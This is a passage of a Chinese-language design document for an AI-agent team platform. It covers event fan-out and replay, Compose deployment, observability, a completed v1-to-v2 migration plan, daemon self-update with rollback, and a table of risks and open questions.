子代理 run 不写员工状态表（run 的 id 直接忽略），办公室按 `runs`（未结束的 run）显示工位，标签 `dev · a17`（[subagents.md](subagents.md) §7）。旧的任务子状态（`walking_to_board` / `claiming` / `returning`、等依赖、等合并队列）随任务机制删除。

`set_status(text, kind?)` 只改气泡文字（保留 10 分钟或到下一次 set_status），不改状态和位置。员工提示里要求“切换工作内容时调用 set_status，用一句中文描述在干什么”。没有 set_status 时气泡由平台生成（“改 PlanList.tsx”“跑 pytest”）。

### 11.4 实时扇出与回放

- 写入顺序：先在事务里分配 `seq` 并写 `at_events`/`at_status_events`，提交后 `PUBLISH project:<pid> {seq, type}`（只带 seq 和小负载；大负载 SSE 层回表读）。SSE 层对每个连接记住已发出的最大 seq，Valkey 通知只当“有新事件”的提示，真正发送的是回表查到的 `seq > last` 的行，所以通知乱序或丢失都不影响。Valkey 断了不丢：SSE 连接重连时用 `Last-Event-ID`（= seq）从 PG 补。用户级事件流（`/api/events`）同理用 `at_users.event_seq`。
- 每条状态事件带 `tier`、`role`、`task_kind`（领取时从任务复制），回放旧任务时不需要回查任务表就能匹配布局规则的 `taskKind`。
- 回放：`GET /api/projects/{pid}/office/replay?from&to` 返回该时段开始时刻的状态快照（从 `at_status_events` 取每员工 `from` 之前最后一条）+ 时段内事件；前端按时间轴 1×/4×/16× 播放，复用实时渲染器。
- 节点命令跨副本：命令先写 `at_node_commands`，再 `PUBLISH node:<id>:cmd`；持有该节点链路的副本收到后发送。

## 12. 部署

### 12.1 compose 服务（同一台机器，沿用 PG17 + Valkey 9.1.2）

| 服务 | 镜像 | 说明 |
| --- | --- | --- |
| `control-plane` | `agent-teams-server:<ver>`（多阶段：`node:22-alpine` 构建 web → `golang:1.25` 构建 → `gcr.io/distroless/static:nonroot`） | `atctl serve`，端口绑定 `${BIND:-127.0.0.1}:${PORT}:${PORT}`，容器内也监听 `PORT`（与 v1 的 `agent-teams` 服务同一写法，对 Caddy）和内网 `:9090`（metrics）；启动前 `atctl migrate up`（单独的一次性服务 `migrate`，`depends_on: service_completed_successfully`）。distroless 里没有 shell 和 curl，健康检查用二进制自带的子命令：`healthcheck: {test: ["CMD", "/atctl", "healthcheck"], interval: 10s, timeout: 3s, retries: 6, start_period: 20s}`（`atctl healthcheck` 请求 `http://127.0.0.1:$PORT/healthz`，非 200 退出 1） |
| `migrate` | 同上镜像，`command: ["migrate","up"]` | 迁移只在这里跑，主服务不跑 DDL |
| `postgres` | `postgres:17-alpine` | 不变 |
| `valkey` | `valkey/valkey:9.1.2` | 不变 |

- 办公室布局：`./office:/srv/office:ro` 挂进 control-plane，`OFFICE_LAYOUT_DIR=/srv/office`，fsnotify 监听。
- 守护进程发布包：镜像内 `/srv/node-dist/agent-teams-node-<ver>.tgz`，由 `/node/dist/` 提供；`install-node.sh` 从控制台下载（不再从 GitHub 分支 pip 安装）。
- Caddy：`reverse_proxy 127.0.0.1:PORT { flush_interval -1 }`。WebSocket（`/nodes/*`）Caddy 自动支持，不需要额外路由规则。
- 部署与升级：`deploy/compose.sh`（项目目录 = 仓库根，env 文件默认 `<repo>/.env`，样例 `deploy/env.example`）。升级时先 `migrate` 再起 `control-plane`（compose 依赖已保证），步骤见仓库 README。

### 12.2 环境变量

沿用 `AGENT_TEAMS_PUBLIC_URL`、`DATABASE_URL`、`VALKEY_URL`、`AGENT_TEAMS_SECRET_KEY`（新增可选 `AGENT_TEAMS_SECRET_KEYS`）、`AGENT_TEAMS_ADMIN_EMAILS`、`PORT`；新增 `OFFICE_LAYOUT_DIR`、`METRICS_ADDR=:9090`、`OTEL_EXPORTER_OTLP_ENDPOINT`（可选）、`GITHUB_WEBHOOK_SECRET`（可选）、`AGENT_TEAMS_ARTIFACT_ORIGIN`（可选，发布文件的独立源，见 §6.5）。v2 不再支持“没有 DATABASE_URL 就用内存”：没有 PG 直接拒绝启动（测试用 testcontainers）。

## 13. 可观测性

- **日志**：控制台 `slog` JSON，每条带 `request_id`、`user_id`、`project_id`、`thread_no`、`node_id`、`session_id`；守护进程 `pino` 同字段，关键日志（会话崩溃、认证失败、协议错误）也通过 `log` 消息回传控制台，存 `at_node_logs`（保留 7 天），节点页可看。
- **指标**（Prometheus）：HTTP 延迟/错误、SSE 连接数、节点在线数、WS 消息速率与 ACK 延迟、发件箱积压、活跃/停放会话数、回合时长、审批等待时长、子代理排队时长、merge_branch 时长、CI 结果、GitHub API 剩余额度、Agent SDK `rate_limit_event` 次数、按员工/项目的估算费用（`total_cost_usd`）和 token 用量。
- **成本**：`result` 里的费用和 usage 落 `at_usage`（按会话/回合），项目首页显示本讨论串估算花费（订阅账号下只是估算，界面写明）。
- **追踪**（可选）：OTel，HTTP → 引擎 → 节点命令用 `trace_id` 贯通（协议信封里带 `trace`）。
- **健康**：`/healthz`（进程活着）、`/readyz`（PG、Valkey 可用、迁移版本匹配）。

## 14. 分阶段交付与迁移（不停机）——历史

> **已完成，仅作历史。** v2 于 2026-11-15 一次性切换上线，Python v1 已退役，代码已从仓库删除；迁移 `00120_drop_v1` 删掉了 v1 独有的表、列和旧对话（data-model.md §3.1）。下面的内容描述当时的迁移设计，其中提到的代理、防护补丁、协议 1 兼容、旧对话只读页都不存在。

> **决定（2026-11-14）：改为一次性切换。** 生产库目前只有 1 个用户、2 个节点、1 个项目，按用户逐个灰度、Go 反向代理 Python、Python 防护补丁和内部接口（§14.1 第 1、2、4、7、8 条，§14.5，§14.6 中与代理有关的步骤）的成本远大于收益，全部不做。做法：v2 在仓库里独立开发并在 rc 上用 docker compose 端到端测通 → 生产库副本上跑 `atctl migrate up`（原表原地扩展，见 data-model.md）并验证 → 生产停 Python、跑迁移、起 Go（同端口，Caddy 不改）→ 节点换 TS 守护进程（令牌不变）。保留 Python 镜像 `agent-teams:rollback-<sha>` 和迁移前的库状态用于回滚；v1 的旧对话在 v2 里只读呈现。下文保留原设计作参考，与本决定冲突处以本决定为准。

### 14.1 原则

1. **Go 做前门，Python 退到后面**：Caddy 只指向 Go；Go 没实现或该用户还在 v1 的请求，反向代理给 Python（HTTP、SSE、WebSocket 都用 `httputil.ReverseProxy`，SSE 设置 `FlushInterval: -1`）。
2. **分流规则（按顺序，第一条命中的生效）**：
   1. **按路径，与用户无关**：`GET|POST|DELETE /mcp`（以及 `/mcp/*`）**始终代理给 Python**，直到 P6。进行中的 v1 运行用内存里的 MCP bearer 令牌（不是会话 cookie）调用 `<PUBLIC_URL>/mcp`，Go 无法、也不需要把它对应到用户；v2 没有 `/mcp`。这条代理用 `FlushInterval: -1`、**不设响应超时**、不缓冲请求体：v1 的 `ask_user`、`approve` 等调用最长可阻塞 86400 s，期间每 30 s 有保活。Go 的 `http.Server.WriteTimeout` 对这条路径关闭（用 `http.ResponseController` 逐请求清除截止时间）。
   2. **按路径**：`/nodes/connect` 先读 hello 再按节点所有者分流（§14.3、协议 §11）。
   3. **按用户**：`at_users.platform_version`（1 | 2，默认 1）。Go 已实现的接口（P1 起的账号、项目、节点、Git、管理）对所有用户由 Go 处理；其余接口对 v1 用户代理给 Python，对 v2 用户由 Go 处理。管理员在 Admin 页切换。
3. **共用数据库，只加不改**：Python 启动时会跑自己的幂等 DDL。v2 迁移在 Python 退役前**只新增表和列（带默认值）**，不改不删 v1 用到的列和约束，不加 v1 写入会违反的约束。v1 会读的表（`at_users` 等）两边语义一致。
4. **v1 必须看不见 v2 的数据（v1 防护补丁，P3 之前上线）**：“只加不改”挡不住语义冲突。v2 的讨论串任务和 v1 共用 `at_tasks`，也用 `pending`/`running`；而 v1 每次启动都跑 `Hub.recover()`：`store.unfinished_conversations()` 是 `SELECT DISTINCT conversation_id FROM at_tasks WHERE status IN ('pending','running')`，不按所有者也不按对话类型过滤，随后对每个对话 `_ensure_live`/`_recover`，用用户的 v1 YAML 团队接管、重跑或改成 `failed`（`INTERRUPTED`），再 `abandon_waiting()` 取消 v2 的提问。v1 的 `GET /api/conversations` 也会把统筹和讨论串对话当普通对话列出来。因此在 Python 上线一个小补丁（见 §14.5 的清单），**作为 P1 的退出标准之一，且必须在 `00010_threads` 迁移之前部署**：
   - 所有“列出 / 恢复 / 懒加载对话”的查询只看 `at_conversations.kind = 'chat'` **且** 所有者 `platform_version = 1`：`unfinished_conversations`（`JOIN at_conversations c ON c.id = t.conversation_id JOIN at_users u ON u.id = c.user_id WHERE c.kind = 'chat' AND u.platform_version = 1`）、对话列表、`_ensure_live`（非 chat 或 v2 用户的对话直接 404，不建 Leader）、`comms.restore` 加载的提问与留言、任务列表。
   - Python 自己的启动 DDL 加上 `ADD COLUMN IF NOT EXISTS kind TEXT NOT NULL DEFAULT 'chat'`（`at_conversations`）和 `platform_version SMALLINT NOT NULL DEFAULT 1`（`at_users`），这样补丁不依赖 Go 迁移的先后（Go 的 `00002` 也加同样的列，两边幂等）。
   - 补丁版 Python 启动时写 `at_settings.platform.legacy_guard = 1`；Go 的 `atctl migrate` 在执行 `00010_threads` 前检查它，没有就拒绝（防止顺序搞错）。
   - Python 的 `TaskView` 对未知状态值（`claimed`、`merging`、`blocked`…）不抛异常（补丁里改成 `str`），作为第二道保险。
   - **CI 冒烟测试**（每个迁移和每次 Python 改动都跑）：种入一个 v2 用户、一个讨论串、`running`/`pending`/`claimed` 的任务、open 的提问和留言 → 重启 Python v1 → 断言这些行一字未改、v1 对话列表里没有它们、没有为它们建 Leader。
5. **节点令牌不换**：哈希方式相同（sha256 hex）；新守护进程读取旧 `node.env` 里的令牌。
6. **GitHub App 路径不变**：Go 实现 `/api/git/github-app/created`、`/installed`、`/install` 与 v1 完全一致，签名 state 互认。
7. **Go 接管的写接口如果在 Python 内存里有副作用，必须同时通知 Python**（§14.5）。
8. **CSRF 分段上线**（§10.1）：v1 网页下线前，没有令牌的 cookie 写请求按同源头放行。

### 14.2 阶段

| 阶段 | 内容 | 用户可见变化 | 退出标准 |
| --- | --- | --- | --- |
| **P0 基线**（约 1 周） | monorepo 布局；`/protocol` schemas 与生成；goose 基线迁移 `00001_v1_baseline.sql` = v1 现有 DDL 的 `IF NOT EXISTS` 版（对生产是空操作，只登记版本）；CI（Go test + sqlc vet + web build + node test + gen diff） | 无 | 在生产库副本上 `migrate up` 无变化 |
| **P1 Go 前门**（约 2 周） | **Python 补丁先上**（§14.1 第 4 条的数据隔离 + §14.5 的内部接口）；Go 实现：认证（scrypt 校验、同一 cookie 与 `at_sessions`）、`/api/me`、项目、Git 连接、GitHub App 全流程、节点 CRUD 与令牌轮换、管理、`/api/team` 读写（仍是 YAML，写 `at_teams`）、`/install-node.sh`；有 Python 内存副作用的写接口按 §14.5 通知 Python；`/mcp` 和其余全部代理给 Python；CSRF 用同源检查（§10.1）；按 §14.6 切换 compose | 无（同一个网页） | 契约测试：录制的 v1 API 请求在 Go 与 Python 上响应一致；**CSRF**：v1 网页无令牌的写请求通过、跨站 Origin 被拒；**MCP**：经代理的 `/mcp` 阻塞调用挂 10 分钟（带 30 s 保活）后正常返回；**副作用**：停用用户、删节点、删 GitHub App、轮换令牌后 Python 侧的对话/MCP 令牌/提问/节点链路/令牌缓存都已清掉，`GET /api/nodes` 的 `online`/`active`/`since` 与 Python 一致；**v1 防护补丁**的冒烟测试通过；生产灰度 3 天无 5xx 增加 |
| **P2 新守护进程**（约 2–3 周，可与 P3 并行） | TS 守护进程：协议 1 兼容（`start/output/exit/cancel`、按 run_id 幂等、磁盘日志重放、退出码约定全同 v1）+ 协议 2；`install-node.sh` v2 原地升级（见 14.3）；控制台按 hello 协商协议 | 节点页显示新版本 | 生产节点全部换成新守护进程，v1 会话照常运行一周 |
| **P3 v2 核心**（约 4 周） | 岗位模板（YAML → 模板的 Go 迁移，旧格式自动转换规则同 threads.md）、统筹、讨论串、员工实例、常驻会话（Claude SDK + Codex app-server）、平台工具、任务池、审批卡片（canUseTool）、事件落库 + 项目 SSE、员工状态管线；网页 Main / Overview / Thread / Team / NewProject / ProjectSettings / Nodes / Mobile。前提：v1 防护补丁已在生产 | 管理员把自己和试用用户切到 v2 | 内部用户用 v2 完成真实讨论串到 PR；审批、断线、控制台重启、守护进程重启、节点重启、**Python 重启**的故障演练都通过 |
| **P4 交付流程**（约 3 周） | worktree、合并队列、CI（轮询 + 可选 webhook）、PR、验收、清理、交付物、项目记忆、审查/决策关卡 | v2 用户可用 | 同一仓库两个讨论串并行跑通合并队列和 CI 失败自动修复 |
| **P5 办公室**（约 2–3 周） | 布局 JSON + Schema + 默认布局、渲染器、寻路、状态 → 位置、回放、岗位形象（look）、布局热更新 | 办公室页上线 | 改 `office/default.json` 后打开的页面 2 秒内重画；回放 1 小时数据流畅 |
| **P6 全量切换与退役** | 逐批把用户切到 v2；旧对话在 v2 里作为“旧对话（只读）”可查看；全部切完后删除 `legacy` 服务和代理代码（含 `/mcp` 路径规则）；CSRF 改为全部要求令牌；之后的迁移才允许删 v1 专用列（`at_teams` 等保留只读一个版本） | 所有人 v2 | Python 下线 2 周无回滚需求 |
| **P7 加固** | 节点密钥对认证、多副本、密钥轮换、配额与限流细化 | — | — |

办公室需求用户已明确提出，P5 可以提前到与 P4 并行（状态管线在 P3 已具备，渲染器只依赖 `status` 事件和布局 JSON）。

### 14.3 节点原地升级

- 目录：`~/.local/share/agent-teams/node-<ver>/`（每个版本一份）+ 软链 `~/.local/share/agent-teams/current → node-<ver>`。
- `install-node.sh` v2：如果存在 `~/.config/agent-teams/node.env`，读取其中的 `AGENT_TEAMS_NODE_TOKEN`、`CONSOLE`、`ROOT`、`MAX_RUNS`（→ `max_active_sessions` 的初值），**不需要用户再复制令牌**；检查 Node ≥ 22（没有就提示用 nvm / 发行版包安装，或下载官方 tarball 到 `~/.local/share/agent-teams/nodejs`）；从控制台下载 tgz 和签名，校验后解到 `node-<ver>/` 并 `npm ci --omit=dev`（拉 Agent SDK 平台包约 366 MB）；把 `current` 指向它；systemd 单元写成 **`ExecStart=<node 绝对路径> %h/.local/share/agent-teams/current/dist/node.mjs`**（单元里不出现版本号）；`--agent-user` 时额外建 `at-agent` 用户和 sudoers 规则（§10.3）；保留旧 venv 和上一个 `node-<ver>/` 各一个版本以便回滚。
- **一键自更新（2026-11 实现）**：版本 id = `package.json` 版本 + 构建号（`node.mjs` 的 sha256 前 8 位，如 `2.0.0+1babdc2e`），守护进程在 `hello.daemon.build` 上报，`pack.mjs` 产出 `agent-teams-node-<id>.tgz`。控制面板的“当前发布”= `at_settings.node_release`（锁定用的覆盖项），没有时取 `NODE_DIST_DIR` 里最新的 tgz；节点卡片比较两者显示“更新”。
- 目录（`~/.local/share/agent-teams`，容器里是 `data` volume）：`releases/<id>/`、`current`、`previous` 两个软链、`upgrade.json`（`switched → confirmed | rolled_back`）、`bin/launch.mjs`。**启动器**（`node/src/launcher.ts`，只用 node 内置模块，不随包自动更新）是 systemd `ExecStart` 和镜像入口实际运行的进程：每次启动前给未确认的 `switched` 计数，超过 3 次或切换后 5 分钟仍未确认就把 `current` 指回 `previous`；运行 `current/node.mjs`，退出码 75 立即重启，其他退出退避重启；容器里先把镜像自带的版本（`AGENT_TEAMS_SEED=/opt/agent-teams-node`）复制进 `releases/`，镜像版本比 volume 里的新时以镜像为准。
- `node.upgrade {version, sha256, signature?, mode: wait_idle|now|cancel, deadline_s?, min_node?}`：只发给 `hello.features` 含 `self_update`（在启动器下运行）的守护进程，否则 409 `upgrade_unsupported`。守护进程：下载、校验 sha256（有 `release.pub` 时再验签名）、解到 `releases/<id>.staging`，锁文件与当前版本相同时硬链接复用 `node_modules`，否则 `npm ci`；然后排空：空闲会话停放，等没有正在跑的回合和后台任务（等用户回答的卡片不算，重启后能接回）；排空期间不扣任何东西，`session.open` 照常启动，发给会话的消息照常投递（停放的会话当场重启），由此起的回合和其它回合一样要等它结束才切换，被切断的回合重启后按原机制续跑、未消费的消息重投；超过 `deadline_s` 放弃这次更新（解除排空，回 `phase: failed`，error 以 `drain_timeout:` 开头），不自动强切，要不要 `mode: now` 由人决定；`mode: now` 不等；切软链、写 `upgrade.json`、exit 75。新版本连上控制面板 60 秒后自我确认（`done`），清理其余版本。每个阶段回 `node.upgrade_result {phase, active_turns?, error?}`，控制面板只在内存里记最近一次（`NodeView.upgrade`），`requested` 2 分钟没回应、`staging` 20 分钟、`restarting` 10 分钟没确认都显示失败。回滚由旧版本重启后报告 `rolled_back`。
- `install-node.sh` 是这套布局的安装与迁移入口：按 id 建目录，同 id 已装好就跳过，从不删除正在运行的版本，保留 node.env 里不归它管的行，写入启动器和指向它的 systemd 单元，把旧的 `node-<ver>` 目录作为 `previous` 保留一次。`--rollback` 交换 `current` / `previous`。发布签名留作第二期（控制面板本就能给员工派任意任务，签名挡不住这条路）。
- 旧 Python 守护进程连到 Go 前门时（协议 1，`hello.protocol == 1`）：该节点属于 v1 用户 → 代理给 Python；属于 v2 用户 → 拒绝并在节点页提示“请升级守护进程”。管理员改某个用户的 `platform_version` 时，控制台关闭该用户所有已代理到 Python 的节点链路（4426），守护进程重连后按新归属重新协商。

### 14.4 数据迁移与回退

详见 `data-model.md` §3。要点：

- 账号、会话、节点、设置、Git 连接、项目：**原表原地扩展**，无需搬数据。
- 团队：`at_teams.config`（YAML）→ `at_roles`，由 goose 的 Go 迁移在用户切到 v2 时按需转换（不是一次性全量，便于回退）；`at_teams` 保留只读。
- 旧对话：`at_conversations.kind` 默认 `chat`；v2 里以“旧对话”只读呈现（消息、任务、提问、留言都能看，接口见 `api.md` §3.13）；切到 v2 的用户的 v1 进行中任务在切换时被标记为 `failed`（“已迁移到 v2”），切换操作要求该用户没有 running 任务（Admin 页显示，可强制）。
- **回退**（把用户的 `platform_version` 改回 1）：前提是 v1 防护补丁已上线，否则 Python 下次重启会接管该用户的 v2 讨论串。回退时控制台：① 把该用户所有活跃讨论串置 `paused`（`pause_reason: 'rolled_back_to_v1'`），中断回合、`session.close` 全部会话、任务池停止派发；② 关闭该用户的 v2 节点链路（守护进程重连后以协议 1 跑 v1 运行）；③ 保留 v2 数据不动。由于 v1 只看 `kind='chat'` 的对话，v2 的统筹和讨论串对话、任务、提问、留言在 v1 里不可见也不会被恢复。再切回 v2 时讨论串保持暂停，由用户在 Thread 页继续。

### 14.5 Python 补丁与 Go 接管接口的副作用

Python 补丁（P1 前上线，P6 随 Python 一起删除）包含两部分：§14.1 第 4 条的数据隔离，以及只在 compose 网络里监听、用 `X-Legacy-Secret: $LEGACY_INTERNAL_SECRET` 认证的内部接口（Caddy 不转发 `/internal/*`，Go 前门对外 404）：

| 内部接口 | 作用（Python 内存里的状态） |
| --- | --- |
| `POST /internal/users/{id}/cutoff` | 关闭该用户所有 live 对话、吊销其 MCP 令牌、取消等待中的提问、断开其节点链路（与 v1 停用/删除用户时的切断逻辑相同） |
| `POST /internal/nodes/{id}/disconnect` | 断开该节点链路，从注册表移除 |
| `POST /internal/github-app/reset` | 清空安装令牌缓存和 App 凭证缓存 |
| `POST /internal/conversations/{id}/close` | 关闭某个 live 对话（项目删除时用） |
| `GET /internal/nodes/live?ids=` | 协议 1 链路的实时字段：`online`、`since`、`active[]`、`max_runs` |

Go 接管的、在 Python 内存里有副作用的接口，**先写库，再同步调用对应内部接口**（失败重试 3 次，仍失败则返回 503 并回滚写库，保证不出现“库里停用了、Python 里还在跑”）：

| Go 接口 | 调用 |
| --- | --- |
| `PATCH /api/admin/users/{id}`（`active: false`、改 `max_nodes` 导致超额） | `cutoff` |
| `DELETE /api/admin/users/{id}` | `cutoff`（在删行之前） |
| `DELETE /api/nodes/{id}`、`POST /api/nodes/{id}/token` | `nodes/{id}/disconnect` |
| `DELETE /api/admin/github-app`、`POST /api/admin/github-app/manifest`（替换 App） | `github-app/reset` |
| `DELETE /api/projects/{pid}`（v1 用户） | 对该项目每个 live 对话 `conversations/{id}/close` |
| `GET /api/nodes`、`GET /api/admin/users`（节点数） | 对协议 1 的链路合并 `nodes/live` 的字段；Go 代理节点 WS 时也自己记录 hello、连接时间和断开时间作为后备（Python 不可用时 `online` 按 Go 看到的链路给出，`active` 为空） |

### 14.6 生产切换手册（P1 上线当天）

现状：`agent-teams` 服务占着 `${BIND}:${PORT}`，Caddy 指向它。Caddy 不改。

1. 在副本库上跑一遍 `atctl migrate up` 和 v1 冒烟测试；确认 Python 补丁版本已在生产运行至少 1 天。
2. 编辑 compose：把 `agent-teams` 服务改名为 `legacy`（镜像、环境、卷不变），**去掉它的 `ports`**，健康检查保留；新增 `migrate` 和 `control-plane`，`control-plane` 用原来的 `ports: ["${BIND:-127.0.0.1}:${PORT}:${PORT}"]`，环境加 `LEGACY_URL=http://legacy:${PORT}`、`LEGACY_INTERNAL_SECRET`。
3. `docker compose run --rm migrate` → `docker compose up -d legacy control-plane`。端口从旧容器移交到新容器之间有几秒不可用：Caddy 在此期间返回 502，节点守护进程和浏览器 SSE 自动重连；进行中的 v1 运行不受影响（运行在节点上，日志可重放）。正在阻塞的 v1 `/mcp` 调用会断开，员工侧按 v1 行为重试。
4. 验证：`/healthz`、登录、项目列表、节点在线状态、一次 v1 对话发消息（经代理）、一次 `/mcp` 调用、GitHub App 安装回调。
5. **回滚**：`docker compose stop control-plane`，把 `legacy` 的 `ports` 加回并改回原名（或直接恢复备份的 compose 文件），`docker compose up -d`。Go 期间写的数据都在 v1 表里、格式相同，Python 直接可用；`00002` 新加的列 Python 不读，留着无害。

## 15. 风险与未决问题

| # | 风险 / 问题 | 影响 | 处理 |
| --- | --- | --- | --- |
| R1 | Agent SDK 未实测项：`interrupt()`、`resume`、`setPermissionMode`、长时间挂起的 `canUseTool`、`priority:'now'`、PreToolUse deny 是否压过 bypass、进程内 MCP 工具长时间阻塞 | 审批、插话、统筹强制、阻塞工具 | P3 第一周写“SDK 验收脚本”逐项实测（脚本入库，升级 SDK 时重跑）。阻塞工具有非阻塞退路（§6.3）；`resume` 不行则会话不 park（多占内存，降低 `max_active_sessions`）；`priority:'now'` 不行则 `interrupt()` + 普通发送 |
| R2 | 每个活跃 Claude 会话一个约 250 MB 子进程；订阅账号多会话共享速率限制 | 节点容量、速率限制 | 会话 park、成员懒启动、`max_active_sessions`；`rate_limit_event` 进指标并在办公室显示“限速中”；调度器在限速时降低派发 |
| R3 | `codex app-server` 标注 experimental，协议大且会变 | Codex 员工 | 精确锁 CLI 版本 + 入库生成的类型；升级前跑 mock 回归（复用调研时写的 mock Responses + MCP 场景）；退路：成员只读任务用 `codex exec --json`（无审批） |
| R4 | 现有 GitHub App 缺 `checks: read`；加权限需每个安装方批准 | CI 关卡 | 没批准时 CI 关卡降级为 off 并提示；GitHub 页显示“需要批准新权限”的链接；新建 App 直接带权限 |
| R5 | Codex `workspace-write` 在无非特权 user namespace 的容器节点不可用 | Codex 审批 | hello 上报 `sandbox_ok`（守护进程启动时试跑 bwrap）；不支持时该节点的 Codex 岗位只能选 read-only 或 danger-full-access（后者须 isolated 节点） |
| R6 | 迁移期 Python 与 Go 共用库：① Python 的启动 DDL 与 v2 迁移冲突；② **语义冲突**：v1 `Hub.recover()` 按 `at_tasks.status IN ('pending','running')` 恢复对话，不分所有者和对话类型，会接管 v2 讨论串、改写任务、取消 v2 提问；v1 对话列表会列出统筹/讨论串对话 | 数据、回退 | ① “只加不改”规则；② v1 防护补丁（只看 `kind='chat'` 且所有者 `platform_version=1`，§14.1 第 4 条）在 P1 上线、早于 `00010`；CI 冒烟测试种入 v2 行后重启 Python v1 并断言不变；回退流程先暂停 v2 讨论串（§14.4） |
| R7 | 内置 `claude` 二进制每节点约 366 MB 下载，锁 SDK 即锁 Claude Code 版本 | 安装、升级 | 控制台提供升级按钮；守护进程支持 `pathToClaudeCodeExecutable` 覆盖（节点页高级设置） |
| R8 | 控制台单副本 | 可用性 | 状态全在 PG，重启无损（会话在节点上继续跑，重连后重放）；P7 多副本 |
| R9 | 员工与守护进程同机运行，可能读到节点令牌和运行时登录；Codex 沙箱只限写不限读 | 凭证泄露 | 隔离级别（§10.3）：推荐 `agent_user`；`sandbox` 级别靠 Claude Bash 沙箱 + 路径拒绝，Codex 员工只派到 `agent_user`/`isolated` 节点；员工令牌按仓库缩小（2026-11-17 起能推送非保护分支、开 PR，保护分支靠 pre-push 钩子和 GitHub 规则集，§8.1、§10.4）。P3 实测 Claude 沙箱的 `denyRead` 对子进程生效、`CLAUDE_CONFIG_DIR` 指向员工不可读目录时 claude 仍能登录；若 Codex 后续支持限制读路径，再放宽 `sandbox` 级别对 Codex 的限制 |
| R10 | 一个项目的事件写入用 `at_projects.event_seq` 行锁串行化 | 高频状态事件时的写吞吐 | 状态去抖 800 ms、事件插入放在事务最后；P5 压测（单项目 30 员工）若锁等待明显，改为“IDENTITY + 安全窗口重读（`seq > last − 200` 且客户端按 id 去重）” |
| Q1 | 每个讨论串的成员是否允许跨项目共享节点额度上限？ | — | 先按节点 `max_active_sessions` 全局限制，不分项目 |
| Q2 | 审查岗是独立会话还是组长兼任？ | — | #119 起平台不审查：组长要审查时起只读 run（定义可以是 `review` 岗） |
| Q3 | 统筹和组长默认模型、成员默认模型 | 成本 | 默认都用 `claude-opus-5-5`（与 v1 约定一致）；没有模型列表，每个岗位（含统筹和组长）在岗位配置里手填模型，项目可以指定覆盖（data-model.md §2.12）。/model 对成员生效；统筹和组长（#143 起）也能在对话里切换到岗位里配置过的方案和模型；#151 起切换一直保留，统筹的切换就是项目设置 `coordinator_pick`，项目 `lead_pick` 只决定新讨论串组长的起步方案，成员不受项目设置影响 |
| Q4 | 项目记忆的上限和摘要方式 | 提示长度 | 已定（§6.7）：记忆按文件存，只注入 MEMORY.md（200 行 / 12 KB），细节按需 `memory_read`；超出时提示员工精简 MEMORY.md |
| Q5 | 办公室布局是全站一个还是每项目可覆盖 | — | 两者都支持：文件提供默认，项目设置可选择/覆盖（`office-layout.md` §7） |
| Q6 | v1 的库功能（`chat`、`run`、SSH/本地节点、`Agent`/`Sequential` 等） | 范围 | v2 不带；保留在 v1 Python 包里，P6 后从仓库删除 |
